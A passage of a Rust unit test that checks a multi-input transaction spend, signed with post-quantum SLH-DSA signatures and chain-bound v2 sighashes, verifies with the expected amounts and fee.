    /// end-to-end with genuine NIST FIPS 205 `SLH-DSA-SHA2-128s` signatures.
    #[test]
    fn hardened_reference_accepts_valid_multi_input_v2_spend() {
        let (sk1, pk1) = keypair(ACVP_SK1_HEX);
        let (sk2, pk2) = keypair(ACVP_SK2_HEX);

        let op0 = outpoint(0x91, 0);
        let op1 = outpoint(0x92, 0);
        let utxo0 = SpentUtxo::new(
            op0,
            100_000_000,
            10,
            SpendTemplate::P2Pqh {
                pubkey_hash: pubkey_hash(&pk1),
            },
        )
        .expect("utxo0");
        let utxo1 = SpentUtxo::new(
            op1,
            100_000_000,
            12,
            SpendTemplate::P2Pqh {
                pubkey_hash: pubkey_hash(&pk2),
            },
        )
        .expect("utxo1");

        let tx_core = TxCore {
            version: TX_VERSION_V1,
            lock_time: 20,
            inputs: vec![
                TxInputCore {
                    prevout: op0,
                    sequence: 0,
                },
                TxInputCore {
                    prevout: op1,
                    sequence: 0,
                },
            ],
            outputs: vec![TxOutput {
                amount_atoms: 199_990_000,
                template_hash: utxo0.template_hash,
            }],
        };

        let txid = tx_core.txid();
        let utxos = [utxo0, utxo1];
        let sha_amounts = hash_all_input_amounts(&utxos);
        let sha_templates = hash_all_input_templates(&utxos);
        let ctx_v2 = chain_bound_context(&MAINNET_CHAIN_ID);

        let d0 = sighash_v2(
            &MAINNET_CHAIN_ID,
            &txid,
            &sha_amounts,
            &sha_templates,
            0,
            &op0,
            utxos[0].amount_atoms,
            &utxos[0].template_hash,
            BRANCH_P2PQH,
            None,
        );
        let d1 = sighash_v2(
            &MAINNET_CHAIN_ID,
            &txid,
            &sha_amounts,
            &sha_templates,
            1,
            &op1,
            utxos[1].amount_atoms,
            &utxos[1].template_hash,
            BRANCH_P2PQH,
            None,
        );
        let sig0 = slh_sign_checked(&d0, &ctx_v2, &sk1, None)
            .expect("sig0")
            .to_vec();
        let sig1 = slh_sign_checked(&d1, &ctx_v2, &sk2, None)
            .expect("sig1")
            .to_vec();

        let wit = TxWitness {
            input_witnesses: vec![
                InputWitness::P2Pqh {
                    pubkey: pk1,
                    signature: sig0,
                },
                InputWitness::P2Pqh {
                    pubkey: pk2,
                    signature: sig1,
                },
            ],
        };

        let summary = verify_regular_transaction(&MAINNET_CHAIN_ID, &tx_core, &wit, &utxos, 20)
            .expect("valid v2 spend must succeed");
        assert_eq!(summary.total_inputs, 200_000_000);
        assert_eq!(summary.total_outputs, 199_990_000);
        assert_eq!(summary.fee_atoms, 10_000);
    }
}
